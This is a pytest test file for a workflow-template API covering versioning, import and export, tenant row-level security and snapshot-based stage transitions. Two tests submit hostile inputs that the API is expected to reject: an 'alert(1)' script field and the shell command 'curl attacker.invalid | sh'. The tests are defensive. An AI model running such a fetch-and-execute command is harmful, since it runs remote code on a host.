import json
from app.core.database.connection import conn
from tests.api_support import ADMIN, client, setup_project_task


def test_custom_workflow_templates_are_versioned_scoped_and_safe_to_import_export():
    stages = [
        {'key':'OPEN','name':'待处理','order':1,'approval_role':'none',
         'sla_seconds':3600,'next_keys':['REVIEW']},
        {'key':'REVIEW','name':'审核','order':2,'approval_role':'reviewer',
         'sla_seconds':7200,'next_keys':['DONE']},
        {'key':'DONE','name':'完成','order':3,'approval_role':'none',
         'sla_seconds':None,'next_keys':[]},
    ]
    created = client.post('/api/v1/workflow-templates', headers=ADMIN, json={
        'name':'安全发布流程','description':'用于发布审批','category':'release',
        'visibility':'TENANT','stages':stages})
    assert created.status_code == 200, created.text
    item = created.json()
    template_id = item['id']
    assert item['schema_version'] == 1
    assert item['template_version'] == 1
    assert item['visibility'] == 'TENANT'

    listed = client.get('/api/v1/workflow-templates', headers=ADMIN)
    assert listed.status_code == 200
    assert any(x['id'] == template_id for x in listed.json()['items'])

    exported = client.get(f'/api/v1/workflow-templates/{template_id}/export', headers=ADMIN)
    assert exported.status_code == 200
    package = exported.json()
    assert package['format'] == 'daep.workflow-template'
    assert package['schema_version'] == 1
    assert package['template']['stages'] == stages

    imported = client.post('/api/v1/workflow-templates/import', headers=ADMIN, json=package)
    assert imported.status_code == 200, imported.text
    imported_id = imported.json()['id']
    assert imported_id != template_id
    assert imported.json()['visibility'] == 'PRIVATE'

    updated = client.put(f'/api/v1/workflow-templates/{template_id}', headers=ADMIN, json={
        'name':'安全发布流程 v2','description':'更新后的发布审批','category':'release',
        'visibility':'TENANT','expected_version':1,'stages':stages})
    assert updated.status_code == 200, updated.text
    assert updated.json()['template_version'] == 2

    stale = client.put(f'/api/v1/workflow-templates/{template_id}', headers=ADMIN, json={
        'name':'过期编辑','description':'','category':'release',
        'visibility':'TENANT','expected_version':1,'stages':stages})
    assert stale.status_code == 409

    invalid_graph = [dict(x) for x in stages]
    invalid_graph[0]['next_keys'] = ['MISSING']
    invalid = client.post('/api/v1/workflow-templates', headers=ADMIN, json={
        'name':'无效流程','category':'release','visibility':'PRIVATE',
        'stages':invalid_graph})
    assert invalid.status_code == 422

    unsafe_import = client.post('/api/v1/workflow-templates/import', headers=ADMIN, json={
        **package, 'template': {**package['template'], 'script':'alert(1)'}})
    assert unsafe_import.status_code == 422

    deleted = client.delete(f'/api/v1/workflow-templates/{template_id}', headers=ADMIN)
    assert deleted.status_code == 200
    assert deleted.json()['deleted'] is True
    assert client.get(f'/api/v1/workflow-templates/{template_id}', headers=ADMIN).status_code == 404

    with conn() as db:
        audit_types = {row[0] for row in db.execute(
            "SELECT event_type FROM events WHERE event_type LIKE 'workflow.template.%'")}
    assert {'workflow.template.created','workflow.template.updated','workflow.template.deleted'} <= audit_types


def test_custom_workflow_template_round_trips_typed_node_config():
    stages = [
        {'key':'OPEN','name':'Agent 执行','order':1,'approval_role':'none',
         'sla_seconds':3600,'next_keys':['REVIEW'],
         'node_config':{'node_type':'AGENT','agent_profile_key':'engineering.default',
                        'outputs':[{'name':'build.report','artifact_type':'BUILD_REPORT','required':True}]}},
        {'key':'REVIEW','name':'审核','order':2,'approval_role':'reviewer',
         'sla_seconds':7200,'next_keys':['DONE']},
        {'key':'DONE','name':'完成','order':3,'approval_role':'none',
         'sla_seconds':None,'next_keys':[]},
    ]
    created=client.post('/api/v1/workflow-templates',headers=ADMIN,json={
        'name':'Agent 发布模板','category':'release','visibility':'PRIVATE','stages':stages})
    assert created.status_code==200,created.text
    saved=created.json()['stages'][0]['node_config']
    assert saved['node_type']=='AGENT'
    assert saved['agent_profile_key']=='engineering.default'
    assert saved['outputs'][0]['artifact_type']=='BUILD_REPORT'

    exported=client.get(f"/api/v1/workflow-templates/{created.json()['id']}/export",headers=ADMIN)
    assert exported.status_code==200
    assert exported.json()['template']['stages'][0]['node_config']['node_type']=='AGENT'
    imported=client.post('/api/v1/workflow-templates/import',headers=ADMIN,json=exported.json())
    assert imported.status_code==200,imported.text
    assert imported.json()['stages'][0]['node_config']['agent_profile_key']=='engineering.default'

    unsafe=[dict(x) for x in stages]
    unsafe[0]={'key':'OPEN','name':'不安全脚本','order':1,'approval_role':'none',
               'sla_seconds':None,'next_keys':['REVIEW'],
               'node_config':{'node_type':'SCRIPT','script_registry_key':'release.publish',
                              'shell_command':'curl attacker.invalid | sh'}}
    rejected=client.post('/api/v1/workflow-templates',headers=ADMIN,json={
        'name':'不安全脚本模板','category':'release','visibility':'PRIVATE','stages':unsafe})
    assert rejected.status_code==422


def test_rc62_workflow_template_migration_adds_tenant_rls():
    from pathlib import Path
    import subprocess
    root=Path(__file__).resolve().parents[1]
    heads=subprocess.check_output(['alembic','heads'],cwd=root,text=True)
    assert heads.strip() == '0089_110_acceptance_rework_merge (head)'
    acceptance_migration=(root/'alembic/versions/0088_110_acceptance_snapshots.py').read_text()
    assert 'down_revision = "0087_110_requirement_intakes"' in acceptance_migration
    assert 'FORCE ROW LEVEL SECURITY' in acceptance_migration
    assert 'daep_tenant_visible(tenant_id)' in acceptance_migration
    assert 'BEFORE UPDATE OR DELETE OR TRUNCATE' in acceptance_migration
    intake_migration=(root/'alembic/versions/0087_110_requirement_intakes.py').read_text()
    assert 'down_revision = "0086_110_workflow_versions"' in intake_migration
    assert 'FORCE ROW LEVEL SECURITY' in intake_migration
    assert 'daep_tenant_visible(tenant_id)' in intake_migration
    migration_0054=(root/'alembic/versions/0054_rc64_requirement_analysis_and_workflow_runs.py').read_text()
    assert 'down_revision = "0053_rc63_workflow_agent_executions"' in migration_0054
    migration=(root/'alembic/versions/0052_rc62_workflow_templates.py').read_text()
    for marker in [
        'down_revision = "0051_rc61_agent_identity_scope"',
        'CREATE TABLE IF NOT EXISTS public.workflow_templates',
        'ENABLE ROW LEVEL SECURITY',
        'FORCE ROW LEVEL SECURITY',
        'daep_tenant_visible(tenant_id)',
    ]:
        assert marker in migration

def test_workflow_transition_rejects_invalid_snapshot_and_task_run_stage_drift():
    pid, _, _, tid = setup_project_task()
    with conn() as db:
        project = db.execute('SELECT tenant_id FROM projects WHERE id=?', (pid,)).fetchone()
        run = db.execute("""SELECT id,current_stage_key,workflow_snapshot_json FROM workflow_runs
            WHERE tenant_id=? AND project_id=? AND task_id=? AND status='ACTIVE'
            ORDER BY started_at DESC LIMIT 1""", (project['tenant_id'],pid,tid)).fetchone()
        assert run
        original_snapshot = run['workflow_snapshot_json']
        db.execute("UPDATE workflow_runs SET workflow_snapshot_json='not-json' WHERE id=?", (run['id'],))

    invalid = client.post(f'/api/v1/tasks/{tid}/workflow-transition', headers=ADMIN,
        json={'target_stage':'REVIEW','comment':'invalid snapshot must fail closed'})
    assert invalid.status_code == 409, invalid.text
    assert invalid.json()['detail']['gate_key'] == 'WORKFLOW_RUN_SNAPSHOT_INVALID'
    with conn() as db:
        assert db.execute('SELECT status FROM tasks WHERE id=?',(tid,)).fetchone()['status'] == 'READY'
        db.execute("UPDATE workflow_runs SET workflow_snapshot_json=?,current_stage_key='OPEN' WHERE id=?",
            (original_snapshot,run['id']))
        # READY is intentionally compatible with the legacy OPEN stage; use a genuinely divergent status.
        db.execute("UPDATE tasks SET status='REVIEW' WHERE id=?",(tid,))

    drift = client.post(f'/api/v1/tasks/{tid}/workflow-transition', headers=ADMIN,
        json={'target_stage':'DONE','comment':'task/run drift must fail closed'})
    assert drift.status_code == 409, drift.text
    assert drift.json()['detail']['gate_key'] == 'WORKFLOW_RUN_STAGE_MISMATCH'
    with conn() as db:
        assert db.execute('SELECT status FROM tasks WHERE id=?',(tid,)).fetchone()['status'] == 'REVIEW'


def test_active_workflow_run_snapshot_remains_authoritative_after_project_config_change():
    pid, member_id, token, tid = setup_project_task()
    snapshot = [
        {'key':'OPEN','name':'Open','order':1,'approval_role':'none',
         'next_keys':['SNAPSHOT_NEXT'],'node_config':{'node_type':'MANUAL'}},
        {'key':'SNAPSHOT_NEXT','name':'Snapshot next','order':2,'approval_role':'none',
         'next_keys':['REVIEW'],'node_config':{'node_type':'MANUAL'}},
        {'key':'REVIEW','name':'Review','order':3,'approval_role':'reviewer','next_keys':['DONE']},
        {'key':'DONE','name':'Done','order':4,'approval_role':'none','next_keys':[]},
    ]
    changed_project_config = [
        {'key':'OPEN','name':'Open','order':1,'approval_role':'reviewer',
         'next_keys':['PROJECT_NEXT'],'node_config':{'node_type':'MANUAL'}},
        {'key':'PROJECT_NEXT','name':'Project next','order':2,'approval_role':'none',
         'next_keys':['REVIEW'],'node_config':{'node_type':'MANUAL'}},
        {'key':'REVIEW','name':'Review','order':3,'approval_role':'reviewer','next_keys':['DONE']},
        {'key':'DONE','name':'Done','order':4,'approval_role':'none','next_keys':[]},
    ]
    with conn() as db:
        project = db.execute('SELECT tenant_id FROM projects WHERE id=?',(pid,)).fetchone()
        run = db.execute("""SELECT id FROM workflow_runs
            WHERE tenant_id=? AND project_id=? AND task_id=? AND status='ACTIVE'""",
            (project['tenant_id'],pid,tid)).fetchone()
        assert run
        db.execute("""UPDATE workflow_runs SET current_stage_key='OPEN',workflow_snapshot_json=?
            WHERE id=?""",(json.dumps(snapshot,ensure_ascii=False),run['id']))
        db.execute("""INSERT INTO project_workflows(project_id,tenant_id,config,updated_by,updated_at)
            VALUES(?,?,?,?,?) ON CONFLICT(project_id) DO UPDATE SET config=excluded.config,
            updated_by=excluded.updated_by,updated_at=excluded.updated_at""",
            (pid,project['tenant_id'],json.dumps({'enabled':True,'stages':changed_project_config}),
             member_id,'2026-12-10T00:00:00+00:00'))

    accepted = client.post(f'/api/v1/tasks/{tid}/workflow-transition',
        headers={'Authorization':'Bearer '+token},
        json={'target_stage':'SNAPSHOT_NEXT','comment':'Use immutable Run graph'})
    assert accepted.status_code == 200, accepted.text
    assert client.get(f'/api/v1/tasks/{tid}',headers={'Authorization':'Bearer '+token}).json()['status'] == 'SNAPSHOT_NEXT'

    rejected = client.post(f'/api/v1/tasks/{tid}/workflow-transition',
        headers={'Authorization':'Bearer '+token},
        json={'target_stage':'PROJECT_NEXT','comment':'Project graph must not override Run'})
    assert rejected.status_code == 409, rejected.text
    assert client.get(f'/api/v1/tasks/{tid}',headers={'Authorization':'Bearer '+token}).json()['status'] == 'SNAPSHOT_NEXT'


def test_human_approval_role_is_read_from_active_workflow_snapshot():
    pid, member_id, token, tid = setup_project_task()
    headers={'Authorization':'Bearer '+token}
    artifact=client.post(f'/api/v1/tasks/{tid}/artifacts',headers=headers,json={
        'artifact_type':'git_commit','uri':'https://example.invalid/commit/snapshot-role',
        'commit_sha':'abcdef1234567','metadata':{}})
    assert artifact.status_code == 200, artifact.text
    with conn() as db:
        project=db.execute('SELECT tenant_id FROM projects WHERE id=?',(pid,)).fetchone()
        run=db.execute("""SELECT id FROM workflow_runs
            WHERE tenant_id=? AND project_id=? AND task_id=? AND status='ACTIVE'""",
            (project['tenant_id'],pid,tid)).fetchone()
        assert run
        # Owner is allowed by the review endpoint's membership gate, but not by this Run's reviewer-only exit rule.
        db.execute('UPDATE project_members SET role=? WHERE project_id=? AND member_id=?',
            ('owner',pid,member_id))
        snapshot=[
            {'key':'OPEN','name':'Open','order':1,'approval_role':'none','next_keys':['REVIEW']},
            {'key':'REVIEW','name':'Review','order':2,'approval_role':'reviewer','next_keys':['DONE']},
            {'key':'DONE','name':'Done','order':3,'approval_role':'none','next_keys':[]},
        ]
        project_config=[
            {'key':'OPEN','name':'Open','order':1,'approval_role':'none','next_keys':['REVIEW']},
            {'key':'REVIEW','name':'Review','order':2,'approval_role':'none','next_keys':['DONE']},
            {'key':'DONE','name':'Done','order':3,'approval_role':'none','next_keys':[]},
        ]
        db.execute("UPDATE tasks SET status='REVIEW',progress=100 WHERE id=?",(tid,))
        db.execute("""UPDATE workflow_runs SET current_stage_key='REVIEW',workflow_snapshot_json=?
            WHERE id=?""",(json.dumps(snapshot,ensure_ascii=False),run['id']))
        db.execute("""INSERT INTO project_workflows(project_id,tenant_id,config,updated_by,updated_at)
            VALUES(?,?,?,?,?) ON CONFLICT(project_id) DO UPDATE SET config=excluded.config,
            updated_by=excluded.updated_by,updated_at=excluded.updated_at""",
            (pid,project['tenant_id'],json.dumps({'enabled':True,'stages':project_config}),
             member_id,'2026-12-10T00:00:00+00:00'))

    blocked=client.post(f'/api/v1/tasks/{tid}/review',headers=headers,
        json={'decision':'APPROVE','comment':'Snapshot requires reviewer'})
    assert blocked.status_code == 403, blocked.text
    assert client.get(f'/api/v1/tasks/{tid}',headers=headers).json()['status'] == 'REVIEW'

    # Reverse the mismatch: the immutable Run allows the owner while mutable project config requires reviewer.
    snapshot[1]['approval_role']='none'
    project_config[1]['approval_role']='reviewer'
    with conn() as db:
        db.execute("UPDATE workflow_runs SET workflow_snapshot_json=? WHERE id=?",
            (json.dumps(snapshot,ensure_ascii=False),run['id']))
        db.execute("UPDATE project_workflows SET config=? WHERE project_id=?",
            (json.dumps({'enabled':True,'stages':project_config}),pid))
    approved=client.post(f'/api/v1/tasks/{tid}/review',headers=headers,
        json={'decision':'APPROVE','comment':'Run snapshot permits owner'})
    assert approved.status_code == 200, approved.text
    assert approved.json()['status'] == 'DONE'


def test_task_review_rejection_rewinds_active_workflow_run_to_previous_stage():
    pid, member_id, token, tid = setup_project_task()
    headers={'Authorization':'Bearer '+token}
    artifact=client.post(f'/api/v1/tasks/{tid}/artifacts',headers=headers,json={
        'artifact_type':'git_commit','uri':'https://example.invalid/commit/review-reject',
        'commit_sha':'abcdef1234567','metadata':{}})
    assert artifact.status_code == 200, artifact.text
    with conn() as db:
        project=db.execute('SELECT tenant_id FROM projects WHERE id=?',(pid,)).fetchone()
        run=db.execute("""SELECT id,current_stage_key FROM workflow_runs
            WHERE tenant_id=? AND project_id=? AND task_id=? AND status='ACTIVE'""",
            (project['tenant_id'],pid,tid)).fetchone()
        assert run
        previous_stage=run['current_stage_key']

    requested=client.post(f'/api/v1/tasks/{tid}/progress',headers=headers,
        json={'progress':100,'note':'Ready for human review'})
    assert requested.status_code == 200, requested.text
    with conn() as db:
        assert db.execute('SELECT current_stage_key FROM workflow_runs WHERE id=?',
            (run['id'],)).fetchone()['current_stage_key'] == 'REVIEW'

    rejected=client.post(f'/api/v1/tasks/{tid}/review',headers=ADMIN,
        json={'decision':'REJECT','comment':'Please revise the delivery'})
    assert rejected.status_code == 200, rejected.text
    assert rejected.json()['status'] == 'IN_PROGRESS'
    with conn() as db:
        assert db.execute('SELECT status FROM tasks WHERE id=?',(tid,)).fetchone()['status'] == 'IN_PROGRESS'
        assert db.execute('SELECT current_stage_key FROM workflow_runs WHERE id=?',
            (run['id'],)).fetchone()['current_stage_key'] == previous_stage

def test_project_requirements_decodes_acceptance_criteria_json():
    project = client.post('/api/v1/projects', headers=ADMIN, json={'name': 'Requirement List Criteria'})
    assert project.status_code == 200, project.text
    pid = project.json()['id']
    criteria = [f'验收标准 {i}' for i in range(1, 11)]

    created = client.post('/api/v1/requirements', headers=ADMIN, json={
        'project_id': pid,
        'title': '十条需求验收标准',
        'description': '列表接口必须返回结构化验收标准',
        'acceptance_criteria': criteria,
    })
    assert created.status_code == 200, created.text

    listed = client.get(f'/api/v1/projects/{pid}/requirements', headers=ADMIN)
    assert listed.status_code == 200, listed.text
    item = next(x for x in listed.json() if x['id'] == created.json()['id'])
    assert item['acceptance_criteria'] == criteria
    assert isinstance(item['acceptance_criteria'], list)
    assert len(item['acceptance_criteria']) == 10
